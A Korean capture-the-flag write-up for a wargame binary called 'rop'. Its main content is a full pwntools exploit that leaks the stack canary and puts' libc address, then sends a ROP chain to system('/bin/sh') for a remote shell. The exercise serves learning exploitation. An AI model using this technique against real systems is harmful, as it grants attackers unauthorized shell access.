---
title: "rop"
date: 2026-12-05
summary: "rop 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-04
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/rop-42c830f66e3d8073aed1ca6c2d3f3858
---
# Structure
![main()](db69a60822.png)
<empty-block/>
<empty-block/>
![checksec](24a708650f.png)
<empty-block/>
<empty-block/>
# Vuln
# Exploit
<empty-block/>
```python
from pwn import *

context.arch = 'amd64'

# p = process('./rop')
p = remote(HOST, PORT)
e = ELF('./rop')
libc = ELF('./libc.so.6')

main = p64(e.sym['main'])
puts_plt = p64(e.plt['puts'])
puts_got = p64(e.got['puts'])
puts_off = libc.sym['puts']
system_off = libc.sym['system']
binsh_off = next(libc.search('/bin/sh'))
pop_rdi_ret = p64(0x400853)
ret = p64(0x400596)

# canary leak
p.sendlineafter(b'Buf: ', b'A'*0x38)
p.recvline()
canary = b'\x00' + p.recvn(7)

# print puts() got addr
payload1 = (b'A'*0x38)+canary+(b'A'*0x8)+pop_rdi_ret+puts_got+puts_plt+main
p.sendlineafter(b'Buf: ', payload1)

# get libc_base
puts_addr = u64(p.recv(6).ljust(8, b'\x00'))
libc_base = puts_addr - puts_off
system_addr = p64(libc_base + system_off)
binsh_addr = p64(libc_base + binsh_off)

# exploit system("/bin/sh")
payload2 = (b'A'*0x38)+canary+(b'A'*0x8)+pop_rdi_ret+binsh_addr+ret+system_addr
p.sendlineafter(b'Buf: ', payload2)
p.interactive()
```
위 코드는 맨 처음 카나리를 릭하고, 릭 한 카나리를 이용하여 
![](c1f9a380a4.png)
플래그를 얻을 수 있다.
# Notes
다른 함수는 물론 main() 함수도 사용할 수 있기에 여러 번 실행이 가능하다.
